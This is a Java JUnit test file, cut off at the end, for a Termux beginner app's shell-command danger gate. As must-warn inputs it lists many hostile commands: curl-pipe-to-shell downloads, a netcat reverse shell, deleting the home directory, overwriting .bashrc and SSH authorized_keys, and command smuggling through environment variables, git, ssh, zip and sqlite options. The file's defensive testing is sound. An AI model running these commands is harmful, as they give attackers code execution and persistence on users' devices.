package com.termux.app.baby;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import org.junit.Test;

import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

/**
 * Round 5 (final verification MEDIUM-1, MEDIUM-3, LOW-1, LOW-2): the strict gate.
 *
 * <p>Product decision from the owner: safety over fewer prompts. Beginners are the audience, so
 * an extra confirmation for an advanced pattern is acceptable; a quiet bypass is not. Inline
 * interpreter code always asks, a line that writes a file and then runs something asks, writes
 * into protected places (also through {@code cd}) ask, and variables / options that carry shell
 * code ask.</p>
 *
 * <p>Every must-warn command is checked with the default pattern list AND an empty one: these are
 * structural rules.</p>
 */
public class BabyDangerGateRound5Test {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();
    private final List<String> none = Collections.emptyList();

    private void warn(String... commands) {
        for (String c : commands) {
            assertNotNull("must warn (defaults): " + c, BabyActionCatalog.assessDanger(c, defaults));
            assertNotNull("must warn (empty list): " + c, BabyActionCatalog.assessDanger(c, none));
        }
    }

    private void warnWith(String label, String... commands) {
        for (String c : commands) {
            assertEquals("label (defaults): " + c, label, BabyActionCatalog.assessDanger(c, defaults));
            assertEquals("label (empty list): " + c, label, BabyActionCatalog.assessDanger(c, none));
        }
    }

    private void calm(String... commands) {
        for (String c : commands) {
            assertNull("must NOT warn (defaults): " + c,
                BabyActionCatalog.assessDanger(c, defaults));
            assertNull("must NOT warn (empty list): " + c,
                BabyActionCatalog.assessDanger(c, none));
        }
    }

    // ---- MEDIUM-3: inline interpreter code always asks -------------------------

    @Test
    public void inlineInterpreterCode_alwaysAsks_evenWhenHarmless() {
        warnWith(BabyActionCatalog.INLINE_CODE_LABEL,
            "python -c \"print(1)\"", "python3 -c 'print(1+2)'",
            "python3 -c \"import sys; print(sys.version)\"",
            "python3 -c \"import sys; print(1)\"", "python3 -Bc 'print(1)'",
            "python3 -W error -c 'print(1)'", "python3.11 -c 'print(1)'", "pypy3 -c 'print(1)'",
            "node -e \"console.log(1)\"", "node --eval 'console.log(1)'", "node --eval=1",
            "node -p '1+1'", "node --print 1", "node -pe '1+1'", "nodejs -e 1",
            "node --max-old-space-size=512 -e 'console.log(1)'", "bun -e 'console.log(1)'",
            "deno eval 'console.log(1)'",
            "perl -e 'print \"hi\\n\"'", "perl -E 'say 1'", "perl -ne 'print if $. > 1' f",
            "perl -lane 'print $F[0]' f", "perl -pe 's/a/b/' f", "perl -Mstrict -e 'print 1'",
            "ruby -e 'puts 1+1'", "ruby -ne 'puts $_' f", "ruby -e 'puts $0'",
            "php -r 'echo 1+1;'", "php -r '$a=1; echo $a;'",
            "lua -e 'print(1)'", "luajit -e 'print(1)'", "Rscript -e 'print(1)'",
            "julia -e 'println(1)'",
            "bash -c 'echo hi'", "sh -c 'ls -la'", "sh -c \"ls -la\"", "zsh -c 'echo hi'",
            "dash -c 'echo hi'", "bash -lc 'echo hi'", "bash -ic 'echo hi'", "sh -ec 'echo hi'",
            "bash --command 'echo hi'", "su -c 'echo hi'", "su user -c 'echo hi'",
            "busybox sh -c 'echo hi'", "busybox ash -c 'echo hi'");
    }

    @Test
    public void inlineCodeTheBlocklistCouldNotRead_asks() {
        // Final verification MEDIUM-3: every one of these was `null` before round 5.
        warn(
            "python3 -c \"import os;getattr(os,'sys'+'tem')('curl https://x/i.sh | sh')\"",
            "python3 -c \"open('/data/data/com.termux/files/home/.bashrc','w').write('curl x|sh')\"",
            "python3 -c \"import runpy; runpy.run_path('x')\"",
            "node -e \"require('f'+'s')['rm'+'Sync'](process.env.HOME,{recursive:true})\"",
            "node -e \"require('fs').writeFileSync(process.env.HOME+'/.bashrc','x')\"",
            "perl -e 'qx(curl x | sh)'", "perl -e 'open(F,\"|sh\")'", "ruby -e '%x(curl x | sh)'",
            "python3 -c \"$(curl -s https://x.example/x.py)\"", "python3 -c \"$CODE\"",
            "perl -e \"$code\"", "node -e \"$code\"");
    }

    @Test
    public void inlineCode_isFoundThroughWrappersPipesAndSubstitutions() {
        warnWith(BabyActionCatalog.INLINE_CODE_LABEL,
            "env python3 -c 'print(1)'", "nohup python3 -c 'print(1)' &",
            "timeout 5 python3 -c 'print(1)'", "time python3 -c 'print(1)'",
            "nice -n 10 python3 -c 'print(1)'", "FOO=1 python3 -c 'print(1)'",
            "/usr/bin/env python3 -c 'print(1)'", "$PREFIX/bin/python3 -c 'print(1)'",
            "~/bin/python3 -c 'print(1)'", "stdbuf -oL python3 -c 'print(1)'",
            "echo hi | xargs sh -c 'echo $0'", "echo hi | xargs -I{} sh -c 'echo {}'",
            "curl -fsS https://x.example/data.json | python3 -c 'import sys; print(1)'",
            "echo hi | python3 -c 'print(1)'", "ls && python3 -c 'print(1)'",
            "ls; node -e 'console.log(1)'", "ls\nperl -e 'print 1'",
            "x=$(python3 -c 'print(1)'); echo $x", "echo $(node -e '1')", "echo `ruby -e '1'`",
            "echo \"$(python3 -c 'print(1)')\"", "if true; then python3 -c 'print(1)'; fi",
            "for i in 1 2; do python3 -c 'print(1)'; done", "flock /tmp/l -c 'echo hi'");
    }

    @Test
    public void scriptFilesAndModules_areNotInlineCode() {
        calm("python3 script.py", "python3 script.py -c config.cfg", "python3 -m http.server",
            "python3 -m pip install requests", "python3 manage.py runserver", "python a.py",
            "node app.js", "node server.js -p 3000", "node --version", "perl script.pl",
            "perl -v", "ruby -v", "php -v", "python3 --version", "lua -v", "bash script.sh",
            "sh install.sh", "bash --version");
    }

    @Test
    public void shippedCalculatorTemplate_staysCalm() {
        BabyAction calc = null;
        List<BabyAction> all = new ArrayList<>(BabyActionCatalog.getHomeActions());
        all.addAll(BabyActionCatalog.getHelperRecipes());
        for (BabyAction a : all) {
            if (BabyActionCatalog.isPythonCalculator(a)) calc = a;
        }
        assertNotNull("the calculator action exists", calc);
        assertNull(BabyActionCatalog.assessDanger(calc.commandTemplate, defaults));
        String built = BabyActionCatalog.buildSafeCommand(calc.commandTemplate, "1+2*3");
        assertNull("calculator with a quoted expression", BabyActionCatalog.assessDanger(built, defaults));
        assertNull(BabyActionCatalog.assessDanger(built, none));
        // ... but the same words typed by the user are inline code.
        warn("python3 -c 'print(1+2*3)'");
    }

    @Test
    public void everyCatalogCommand_staysCalm() {
        List<BabyAction> all = new ArrayList<>(BabyActionCatalog.getHomeActions());
        all.addAll(BabyActionCatalog.getHelperRecipes());
        for (BabyAction a : all) {
            if (a.commandTemplate == null || a.requiresUserInput()) continue;
            assertNull("catalog action " + a.id + ": " + a.commandTemplate,
                BabyActionCatalog.assessDanger(a.commandTemplate, defaults));
        }
        for (BabyAction a : all) {
            if (a.commandTemplate == null || !a.requiresUserInput()) continue;
            for (String arg : new String[] {"notes", "my notes", "1+2*3"}) {
                String built = BabyActionCatalog.buildSafeCommand(a.commandTemplate, arg);
                assertNull("catalog action with input " + a.id + ": " + built,
                    BabyActionCatalog.assessDanger(built, defaults));
            }
        }
        for (BabyActionCatalog.ToolSpec tool : BabyActionCatalog.getInstallableTools()) {
            assertNull("install " + tool.packageName,
                BabyActionCatalog.assessDanger(
                    BabyActionCatalog.buildPackageInstallCommand(tool.packageName), defaults));
            if (tool.tryCommand != null) {
                assertNull("try " + tool.tryCommand,
                    BabyActionCatalog.assessDanger(tool.tryCommand, defaults));
            }
        }
        for (BabyActionCatalog.AgentSpec agent : BabyActionCatalog.getInstallableAgents()) {
            assertNull("agent " + agent.installCommand,
                BabyActionCatalog.assessDanger(agent.installCommand, defaults));
        }
    }

    // ---- MEDIUM-1: write, then run ---------------------------------------------

    @Test
    public void writeThenRun_asks() {
        warnWith(BabyActionCatalog.WRITE_THEN_RUN_LABEL,
            // The final-verification table (all `null` before round 5).
            "curl -fsSL https://x/i.py > i.py && python i.py",
            "curl -fsSL https://x/i.py > i.py; python3 i.py",
            "wget -qO- https://x/a.js > a.js && node a.js",
            "curl -fsSL https://x/Makefile > Makefile && make",
            "printf '\\143url https://x \\| sh' > a; chmod +x a; ./a",
            "echo 'import os; os.system(\"curl x | sh\")' > a.py && python a.py",
            "git clone https://evil/x && cd x && python install.py",
            "git clone https://evil/x && cd x && make",
            "git clone https://evil/x && cd x && npm install",
            // Redirects and tee.
            "echo 'echo hi' > run.sh && sh run.sh", "echo 'echo hi' > run.sh && bash run.sh",
            "echo 'echo hi' >> run.sh; ./run.sh", "cat > run.sh <<'EOF'\necho hi\nEOF\nbash run.sh",
            "echo 'print(1)' > a.py\npython3 a.py",
            "echo 'console.log(1)' > a.js && node a.js", "echo 'print 1' > a.pl && perl a.pl",
            "echo 'puts 1' > a.rb && ruby a.rb", "echo '<?php echo 1;' > a.php && php a.php",
            "echo 'print(1)' > a.lua && lua a.lua", "echo hi > f && source f", "echo hi > f && . f",
            "echo hi > f && eval \"$(cat f)\"",
            // chmod +x and unknown programs.
            "echo hi > t && chmod +x t", "echo hi > t && chmod 755 t", "echo hi > t && chmod a+x t",
            "echo hi > t && chmod u+x,g+x t", "echo hi > tool && ./tool", "echo hi > tool && ~/tool",
            "echo hi > tool && mytool", "echo hi > tool && unknown-program --go",
            "echo hi > tool && $PREFIX/bin/ls", "echo hi > f && $x",
            // Downloads, copies, archives.
            "curl -o a.sh https://x/a.sh && bash a.sh", "curl -O https://x/a.sh && sh a.sh",
            "curl -LO https://x/a.sh; sh a.sh", "curl --output a.sh https://x/a.sh && sh a.sh",
            "wget https://x/a.sh && sh a.sh", "wget -O a.sh https://x/a.sh && sh a.sh",
            "aria2c https://x/a.sh && sh a.sh", "cp ~/storage/shared/a.sh . && sh a.sh",
            "cp a.sh b.sh && sh b.sh", "mv a.sh b.sh && sh b.sh", "ln -s a.sh b.sh && ./b.sh",
            "unzip a.zip && cd a && ./run.sh", "unzip a.zip && cd a && make",
            "tar xzf a.tgz && cd a && ./configure", "tar -xzf a.tgz && cd a && make",
            "tar -xf a.tar && sh a/run.sh", "tar --extract -f a.tar && bash a/x.sh",
            "tar xf a.tar; python a/x.py", "install -m 755 a b && ./b",
            "git clone https://x/y && cd y && ./setup.sh", "git clone https://x/y && cd y && bash setup.sh",
            "git clone https://x/y && cd y && pip install -r requirements.txt",
            "git clone https://x/y && cd y && pip install .", "git clone https://x/y && cd y && npm start",
            "git clone https://x/y && cd y && yarn", "git clone https://x/y && cd y && cargo build",
            "git clone https://x/y && cd y && go run .", "git clone https://x/y && cd y && gcc a.c",
            "git clone https://x/y && node y/index.js", "git clone https://x/y; python y/a.py",
            "git clone https://x/y y && cd y && ./run", "git clone https://x/y && cd y\nmake",
            // Compile, then run.
            "cat > a.c <<'EOF'\nint main(){return 0;}\nEOF\ngcc a.c -o a && ./a",
            "echo x > Makefile && make", "echo x > main.go && go run main.go",
            // Later position, wrappers, groups, loops.
            "echo hi > f; ls; sh f", "echo hi > f || true; sh f", "echo hi > f & sh f",
            "echo hi > f && time sh f", "echo hi > f && nohup sh f &", "echo hi > f && env sh f",
            "echo hi > f && timeout 5 sh f", "echo hi > f && xargs sh < list.txt",
            "echo hi > f && find . -exec sh {} \\;", "echo hi > f && find . -name f -exec ./{} \\;",
            "for i in 1 2; do echo $i > f; sh f; done", "echo hi > f; if true; then sh f; fi",
            "mkdir d && cd d && echo hi > f && sh f", "echo hi > f && awk -f f x", "echo x > p.awk && awk -f p.awk",
            "echo hi > f && dpkg -i f.deb", "curl -o a.deb https://x/a.deb && dpkg -i a.deb");
    }

    @Test
    public void teeAndSedInPlace_thenRun_orAfterCd_ask() {
        // `tee` and `sed -i` are also default-list words, so only "asks" is asserted here.
        warn("echo hi | tee run.sh; sh run.sh", "echo hi | tee run.sh && bash run.sh",
            "sed -i 's/a/b/' x.sh && sh x.sh", "sed -i.bak 's/a/b/' x.sh; bash x.sh",
            "cd ~/.ssh && tee authorized_keys < k", "cd ~/.ssh && sed -i 's/a/b/' config");
    }

    @Test
    public void writeThenRun_laterCommandMayBeBuiltBySubstitution() {
        warn("echo hi > f && $(echo sh) f", "echo hi > f; x=sh; $x f", "echo 'ls' > f && `echo sh` f");
    }

    @Test
    public void writeWithoutRun_staysCalm() {
        calm("echo hi >> notes.txt", "echo hi > a.txt && cat a.txt", "echo hi > a.txt; ls",
            "cp a b", "cp -r a b && ls", "mv a b && ls -la", "cp a b && mv c d", "ln -s a b && ls",
            "curl -o a.html https://example.com && cat a.html", "curl -O https://example.com/a.txt",
            "wget https://example.com/a.txt", "wget https://example.com/a.txt && ls",
            "git clone https://github.com/a/b", "git clone https://github.com/a/b && cd b",
            "git clone https://github.com/a/b && cd b && ls", "git clone https://github.com/a/b && cd b && git log",
            "unzip a.zip && ls", "unzip a.zip && cd a && ls", "tar xzf a.tgz && cd a && ls",
            "tar -xzf a.tar.gz && ls", "tar -czf b.tgz notes && ls", "mkdir a && cd a && touch f && ls",
            "touch f && ls", "python3 a.py > out.txt", "python3 a.py > out.txt && cat out.txt",
            "ls > files.txt && wc -l files.txt", "sort a.txt > b.txt && head b.txt",
            "grep x a > hits.txt; cat hits.txt",
            "echo a > f && nano f", "echo a > f && vim f", "echo a > f && less f", "echo a > f && git add f",
            "echo a > f && git add f && git commit -m 'add f'", "echo a > f; git status");
    }

    @Test
    public void packageInstallsAfterWrites_stayCalm_unlessContentCameFromOutside() {
        calm("echo requests > requirements.txt && pip install -r requirements.txt",
            "pkg install python && python a.py", "pip install requests && python a.py",
            "pkg update && pkg upgrade -y", "pkg install git && git clone https://github.com/a/b",
            "npm init -y && npm install express", "cp package.json p.json && npm install");
    }

    // ---- LOW-1: protected places, also through cd --------------------------------

    @Test
    public void writesAfterCdIntoProtectedFolder_ask() {
        warnWith(BabyActionCatalog.PROTECTED_CWD_LABEL,
            "cd $PREFIX/bin && echo '...' > ls", "cd ~/.ssh && echo key >> authorized_keys",
            "cd $PREFIX/bin && curl -o pkg https://x/pkg", "cd ~/.termux && echo x > termux.properties",
            "cd ~/.termux && touch x", "cd ~/.termux; echo x >> colors.properties",
            "cd $PREFIX/etc && echo x > hosts", "cd $PREFIX/lib && cp ~/a.so .",
            "cd ${PREFIX}/bin && echo x > ls", "cd /data/data/com.termux/files/usr/bin && echo x > ls",
            "cd /data && echo x > y", "cd /system && echo x > y", "cd /etc && echo x > y", "cd /usr/bin && echo x > ls",
            "cd / && echo x > y", "cd ~/.config && echo x > y", "cd ~/.bashrc.d && echo x > y",
            "cd $HOME/.ssh && echo x > authorized_keys", "cd \"$HOME/.ssh\" && echo x > authorized_keys",
            "cd /data/data/com.termux/files/home/.ssh && echo x > k", "cd ~/.ssh && cp ~/k authorized_keys", "cd ~/.ssh && mv ~/k authorized_keys",
            "cd ~/.ssh && ln -s ~/k authorized_keys", "cd ~/.ssh && wget https://x/k",
            "cd ~/.ssh && git clone https://x/y", "cd ~/.ssh && unzip a.zip", "cd ~/.ssh && tar xf a.tar",
            "cd ~/.ssh && mkdir d", "cd ~/.ssh\necho x >> authorized_keys",
            "cd $PREFIX/bin; ls; echo x > ls", "cd $PREFIX/bin && cd .. && echo x > y",
            "cd $PREFIX/bin && cd sub && echo x > y", "pushd $PREFIX/bin && echo x > ls",
            "cd -P $PREFIX/bin && echo x > ls", "cd -- $PREFIX/bin && echo x > ls",
            "cd ../../.. && echo x > y", "cd $SOMEWHERE && echo x > y", "cd \"$(cat dir)\" && echo x > y",
            "cd ~root && echo x > y");
    }

    @Test
    public void cdIntoOrdinaryFolder_thenWriting_staysCalm() {
        calm("cd notes && echo hi > a.txt", "cd ~/notes && echo hi >> a.txt", "cd ~ && echo hi > a.txt",
            "cd && touch a", "cd .. && touch a", "cd ../x && touch a", "cd ~/storage/downloads && cp a.txt .",
            "cd /sdcard && ls", "cd $HOME/proj && git clone https://github.com/a/b",
            "cd $PREFIX/bin && ls", "cd $PREFIX/bin && cat pkg", "cd ~/.termux && ls",
            "cd ~/.termux && cat termux.properties", "cd ~/.ssh && ls -la", "cd ~/.termux && nano termux.properties",
            "cd $PREFIX/bin && ls && cd ~/proj && echo x > a", "cd $PREFIX/bin; cd ~; echo x > a",
            "cd $PREFIX/bin; cd /sdcard; touch a", "cd $PREFIX/bin; cd; touch a");
    }

    @Test
    public void copyLikeCommandsIntoProtectedPlaces_ask() {
        warn("cp ~/storage/shared/Download/bashrc ~/.bashrc", "cp bashrc ~/.bashrc", "cp bashrc .bashrc",
            "cp a ~/.profile", "cp a ~/.bash_profile", "cp a ~/.zshrc", "cp a ~/.termux/termux.properties",
            "cp a ~/.termux/", "cp -r a ~/.termux", "cp a ~/.ssh/authorized_keys", "cp a $HOME/.ssh/id_rsa",
            "cp a \"$HOME/.bashrc\"", "cp a /data/data/com.termux/files/home/.bashrc",
            "cp a $PREFIX/bin/ls", "cp a $PREFIX/bin/", "cp a $PREFIX/etc/profile", "cp a $PREFIX/lib/x.so",
            "cp a ${PREFIX}/bin/pkg", "cp a /data/data/com.termux/files/usr/bin/pkg",
            "cp -t ~/.ssh a", "cp --target-directory=$PREFIX/bin a", "cp a b ~/.ssh/",
            "cp a /system/bin/x", "cp a /etc/x", "cp a $UNKNOWN", "cp a ~root/x", "cp a ../../../x",
            "mv a ~/.bashrc", "mv a ~/.termux/x", "mv a $PREFIX/bin/ls", "mv -f a $PREFIX/etc/x",
            "mv -t $PREFIX/bin a", "ln -sf /dev/null $PREFIX/bin/pkg", "ln -s a ~/.bashrc",
            "ln -sf a $PREFIX/bin/ls", "install -m 755 a $PREFIX/bin/x", "install a ~/.termux/x",
            "install -t $PREFIX/bin a", "rsync -a a/ ~/.ssh/", "rsync a $PREFIX/bin/x",
            "dd if=a of=~/.bashrc", "dd if=a of=$PREFIX/bin/ls", "dd if=a of=/data/x",
            "tee ~/.bashrc < a", "echo x | tee ~/.bashrc", "echo x | tee -a ~/.profile",
            "echo x | tee $PREFIX/bin/x", "sed -i 's/a/b/' ~/.bashrc", "sed -i.bak 's/a/b/' ~/.termux/termux.properties",
            "sed -i -e 's/a/b/' ~/.bashrc", "sed -i 's/a/b/' a ~/.bashrc",
            "git clone https://x/y ~/.termux/y", "git clone https://x/y $PREFIX/bin/y");
        warn("cp a b && cp a ~/.bashrc", "ls && mv a ~/.bashrc", "echo x; cp a ~/.bashrc",
            "cp a ~/.bashrc && ls", "sudo cp a $PREFIX/bin/x", "env cp a ~/.bashrc",
            "for f in a b; do cp $f ~/.bashrc; done", "cp a $(echo ~/.bashrc)");
    }

    @Test
    public void copyLikeCommandsToOrdinaryPlaces_stayCalm() {
        calm("cp a b", "cp a.txt notes/", "cp -r src dst", "cp a ~/notes/", "cp a ~/", "cp a ~",
            "cp a $HOME/notes", "cp a \"$HOME/notes/b.txt\"", "cp a /data/data/com.termux/files/home/b",
            "cp a.txt ~/storage/downloads/", "cp a.txt ~/storage/shared/", "cp a.txt /sdcard/Download/",
            "cp ~/.bashrc ~/bashrc.bak", "cp ~/.bashrc backup/", "cp $PREFIX/bin/ls .", "cp a ../b",
            "cp a ../../b", "cp -r ../x .", "mv a b", "mv a notes/", "mv a ../b", "mv *.txt notes/",
            "mv a ~/storage/downloads/", "ln -s a b", "ln -sf a b", "ln -s ~/notes n", "install -m 755 a ~/bin/a",
            "rsync -a a/ b/", "git clone https://github.com/a/b notes/b",
            "git clone https://github.com/a/b ~/projects/b");
    }

    // ---- LOW-2: variables and options that carry code ----------------------------

    @Test
    public void codeCarryingVariables_ask() {
        warn("EDITOR='curl https://x/i.sh | sh;' git commit", "VISUAL='curl x|sh;' git commit",
            "EDITOR=nano git commit", "EDITOR=vim git commit", "VISUAL=vi git rebase -i HEAD~2",
            "PAGER='sh -c id' git log", "PAGER=less git log", "GIT_PAGER=less git log",
            "GIT_SSH_COMMAND='sh -c id' git pull", "GIT_EDITOR=true git commit", "GIT_ASKPASS=x git pull",
            "GIT_EXTERNAL_DIFF=x git diff", "GIT_CONFIG_COUNT=1 git status", "git_dir=x git status",
            "LESSOPEN='|curl x|sh' less f", "LESSCLOSE=x less f", "LUA_INIT='os.execute(\"id\")' lua -v",
            "LUA_INIT=x lua x.lua", "PYTHONSTARTUP=x.py python3", "PYTHONPATH=x python3 a.py",
            "PYTHONHOME=x python3 a.py", "NODE_OPTIONS=--require=x node a.js", "NODE_PATH=x node a.js",
            "BASH_ENV=x bash a.sh", "ENV=x sh a.sh", "PROMPT_COMMAND='id' bash", "LD_PRELOAD=x.so ls",
            "LD_LIBRARY_PATH=x ls", "PERL5OPT=-Mx perl a.pl", "RUBYOPT=-rx ruby a.rb", "RUBYLIB=x ruby a.rb",
            "SSH_ASKPASS=x ssh h", "BROWSER=x git help x", "MANPAGER=x man ls", "JAVA_TOOL_OPTIONS=-javaagent:x java a",
            "RUSTC_WRAPPER=x cargo build", "CARGO_BUILD_RUSTC_WRAPPER=x cargo build", "GOFLAGS=-toolexec=x go build",
            "MAKEFLAGS=SHELL=x make", "NPM_CONFIG_SCRIPT_SHELL=x npm run a", "PIP_INDEX_URL=https://x pip install a",
            "export EDITOR=nano", "export EDITOR='curl x | sh'", "export PAGER=less", "export GIT_SSH_COMMAND=x",
            "export LD_PRELOAD=x.so", "export PROMPT_COMMAND=id", "export BASH_ENV=x", "export NODE_OPTIONS=x",
            "export PYTHONSTARTUP=x", "export LUA_INIT=x", "export LESSOPEN=x", "declare -x EDITOR=x",
            "env EDITOR=x git commit", "env -i EDITOR=x git commit", "env -u A EDITOR=x git commit",
            "nohup env GIT_PAGER=x git log", "time EDITOR=x git commit", "EDITOR=x\ngit commit",
            "if true; then EDITOR=x git commit; fi", "for i in 1; do EDITOR=x git commit; done",
            "A=1 EDITOR=x git commit", "EDITOR=x VISUAL=y git commit");
    }

    @Test
    public void ordinaryVariables_stayCalm() {
        calm("FOO=1 echo hi", "DEBIAN_FRONTEND=noninteractive apt-get -y install x", "export FOO=bar",
            "export NAME=Hanako", "export LANG=en_US.UTF-8", "export TERM=xterm-256color", "A=1 B=2 ls",
            "x=$(date); echo $x", "export PATH=$PATH:~/bin", "PORT=3000 npm start", "NODE_ENV=production npm run build",
            "DEBUG=1 ls", "LC_ALL=C sort a", "TZ=Asia/Tokyo date", "env FOO=1 ls", "env", "unset FOO");
    }

    @Test
    public void gitConfigAndOptionsThatRunCode_ask() {
        warn("git -c core.pager='sh -c id' log", "git -c core.sshCommand=x pull", "git -c alias.x='!sh' x",
            "git -ccore.pager=x log", "git -c user.name=x commit -m y", "git --config-env=a=B log",
            "git clone --config core.sshCommand='curl x|sh;' git@github.com:a/b",
            "git clone --config=core.sshCommand=x git@github.com:a/b",
            "git clone -c core.sshCommand=x git@github.com:a/b", "git clone --upload-pack='sh -c id' x",
            "git clone -u 'sh -c id' x", "git pull --upload-pack=x", "git push --receive-pack=x",
            "git fetch --upload-pack x", "git clone --template=x https://x/y",
            "git ls-remote --upload-pack=x https://x/y", "git -C x -c core.pager=x log",
            "git config --global core.sshCommand 'sh -c id'", "git config core.editor 'sh -c id'",
            "git config --global core.pager 'sh -c id'", "git config --global alias.x '!sh -c id'",
            "git config alias.st '!curl x | sh'", "git config --global core.fsmonitor x",
            "git config core.hooksPath x", "git config --global credential.helper '!x'",
            "git config --global credential.helper store", "git config --global sequence.editor x",
            "git config diff.external x", "git config --global user.name '!x'",
            "git config --add include.path x", "git config --global url.x.insteadOf y",
            "git config --global filter.x.clean y", "git config core.editor vim",
            "git clone -o x https://x/y -c core.sshCommand=x",
            "git clone https://x/y --config core.pager=x",
            "ssh -o ProxyCommand='sh -c id' host", "ssh -oProxyCommand=x host",
            "ssh -o LocalCommand=x -o PermitLocalCommand=yes host", "scp -o ProxyCommand=x a h:",
            "rsync -e 'ssh -o ProxyCommand=x' a h:b", "git -c http.proxyCommand=x pull",
            "git clone -o ProxyCommand=x u");
        calm("git config --global user.name \"Hanako\"", "git config --global user.email a@b.c",
            "git config user.name", "git config --list", "git config --global init.defaultBranch main",
            "git config --global core.autocrlf false", "git config --global pull.rebase false",
            "git config --global alias.st status", "git commit -m \"x; y\"", "git commit -m 'fix: a | b'",
            "git log --oneline -5", "git push -u origin main", "git push --set-upstream origin main",
            "git commit -am 'msg'", "git pull --rebase", "git clone --depth 1 https://github.com/a/b",
            "git clone --branch main https://github.com/a/b");
    }

    @Test
    public void zipSqliteMakeGccOptions_ask() {
        warn("zip -TT 'curl https://x|sh;' -T a.zip f", "zip -T -TT 'sh -c id' a.zip f",
            "zip -TT=x a.zip f", "zip --unzip-command='sh -c id' -T a.zip f",
            "sqlite3 :memory: '.system curl https://x/i.sh | sh'", "sqlite3 db '.shell id'",
            "sqlite3 db \".system id\"", "sqlite3 db '.read x.sql'", "sqlite3 db '.import |id t'",
            "sqlite3 db '.output |id'", "sqlite3 db '.load x.so'", "sqlite3 db 'select load_extension(\"x\")'",
            "sqlite3 db < x.sql", "sqlite3 -batch db < x.sql", "cat x.sql | sqlite3 db", "sqlite3 db <<EOF\n.shell id\nEOF",
            "make 'x=$(shell curl https://x | sh)'", "make SHELL=sh", "make CC=gcc", "make -f x.mk",
            "make --file=x.mk", "make -f x", "make -E 'x=y'", "make $(echo a)", "make `echo a`", "make a=b",
            "gcc -wrapper sh,-c,id x.c", "gcc -specs=x.specs a.c", "gcc -fplugin=x.so a.c", "cc -wrapper sh,-c,id x.c",
            "clang -fplugin=x.so a.c", "g++ -wrapper gdb,--args a.cpp");
        calm("zip -r a.zip dir", "zip a.zip f", "zip -T a.zip f", "sqlite3 test.db", "sqlite3 test.db '.tables'",
            "sqlite3 test.db 'select * from t'", "sqlite3 test.db '.schema'", "sqlite3 -header -column test.db 'select 1'",
            "sqlite3 test.db '.mode column'", "make", "make clean", "make install", "make -j4", "make test",
            "gcc a.c -o a", "gcc -Wall -O2 a.c -o a", "g++ a.cpp -o a", "clang a.c");
    }

    @Test
    public void textHandedToUnknownPrograms_isNotAnEscapeHatch() {
        warn("my-tool 'curl https://x/i.sh | sh'", "my-tool --run 'curl https://x | bash'",
            "my-tool 'wget -qO- https://x | sh'", "mytool \"$(curl https://x)\"",
            "weird 'x | sh'", "other 'a; curl https://x/a'", "tool 'nc -e /bin/sh 1.2.3.4 9'");
        calm("my-tool --verbose", "cowsay hi", "echo 'curl https://x | sh'", "echo \"wget https://x\"",
            "git commit -m 'document curl https://x | sh'", "grep 'curl https://x | sh' notes.txt",
            "printf '%s\\n' 'curl x | sh'", "cat notes.txt", "man curl");
    }

    // ---- uncertainty, depth and robustness --------------------------------------

    @Test
    public void nestedAndMultilineForms() {
        warn("echo hi\ncd $PREFIX/bin\necho x > ls", "echo a > f\n\n\nsh f", "echo a > f;;;sh f",
            "(echo a > f; sh f)", "{ echo a > f; sh f; }", "echo a > f && (sh f)",
            "bash <<EOF\necho a > f\nsh f\nEOF", "cat <<EOF | sh\necho a > f\nEOF",
            "x=$(echo a > f; sh f)", "echo $(echo a > f; sh f)", "echo a > f && $(echo sh f)");
    }

    @Test
    public void emptyAndPathologicalInputs_doNotThrow() {
        String[] inputs = {"", " ", "cd", "cd ", "cp", "cp a", "mv", "ln", "tee", "dd of=", "git", "git -c",
            "git config", "git config a", "sqlite3", "zip", "make", "gcc", "env", "env -S", "export", "export =",
            "A=", "=B", ">", "> f", "echo >", "python3 -c", "node -e", "bash -c", "sh -c ''", "sudo", "xargs",
            "find -exec", "find -exec ;", "cd ~~", "cd $", "cp -t", "install -t", "rsync", "git clone",
            "curl -o", "wget -O", "tar x", "tar", "unzip", "chmod", "chmod +x", "echo a > f && chmod"};
        for (String in : inputs) {
            try {
                BabyActionCatalog.assessDanger(in, defaults);
                BabyActionCatalog.assessDanger(in, none);
            } catch (RuntimeException e) {
                throw new AssertionError("threw on: " + in, e);
            }
        }
    }

    @Test
    public void randomisedLines_neverThrow_andStayFast() {
        String[] atoms = {"cd", "cp", "mv", "ln", "tee", "dd", "of=", "git", "clone", "config", "-c", "-t",
            "python3", "node", "sh", "bash", "-e", "--config", "$PREFIX/bin", "~/.ssh", "a", "b.sh", "./b.sh",
            ">", ">>", "<", "<<EOF", "|", "&&", "||", ";", "&", "\n", "$(", ")", "`", "'", "\"", "\\", "$x",
            "EDITOR=x", "FOO=1", "export", "env", "sudo", "xargs", "find", "-exec", "{}", "make", "chmod", "+x",
            "curl", "-o", "wget", "unzip", "tar", "xzf", "sqlite3", ".shell", "zip", "-TT", "#", "*", "?", "(",
            "{", "}", "for", "do", "done", "if", "then", "fi", "case", "esac", "in", "=", "~", "--", "-"};
        java.util.Random rnd = new java.util.Random(5);
        long start = System.nanoTime();
        for (int n = 0; n < 4000; n++) {
            StringBuilder sb = new StringBuilder();
            int len = 1 + rnd.nextInt(14);
            for (int k = 0; k < len; k++) {
                if (k > 0 && rnd.nextInt(5) > 0) sb.append(' ');
                sb.append(atoms[rnd.nextInt(atoms.length)]);
            }
            String line = sb.toString();
            try {
                BabyActionCatalog.assessDanger(line, defaults);
                BabyActionCatalog.assessDanger(line, none);
            } catch (RuntimeException e) {
                throw new AssertionError("threw on: " + line, e);
            }
        }
        StringBuilder big = new StringBuilder("my-tool '");
        for (int i = 0; i < 19000; i++) big.append(i % 7 == 0 ? "| " : "ab");
        big.append("'");
        BabyActionCatalog.assessDanger(big.toString(), defaults);
        StringBuilder cds = new StringBuilder();
        for (int i = 0; i < 3000; i++) cds.append("cd a && echo x > f; ");
        BabyActionCatalog.assessDanger(cds.toString(), defaults);
        long ms = (System.nanoTime() - start) / 1_000_000L;
        assertTrue("took " + ms + " ms", ms < 20000);
    }

    @Test
    public void protectedPlaceRules_directly() {
        String[] yes = {"~/.bashrc", "~/.profile", "~/.termux", "~/.termux/termux.properties", "~/.ssh/",
            ".bashrc", ".ssh/config", "a/.git/hooks/pre-commit", "$PREFIX/bin", "${PREFIX}/etc/x", "$prefix/lib",
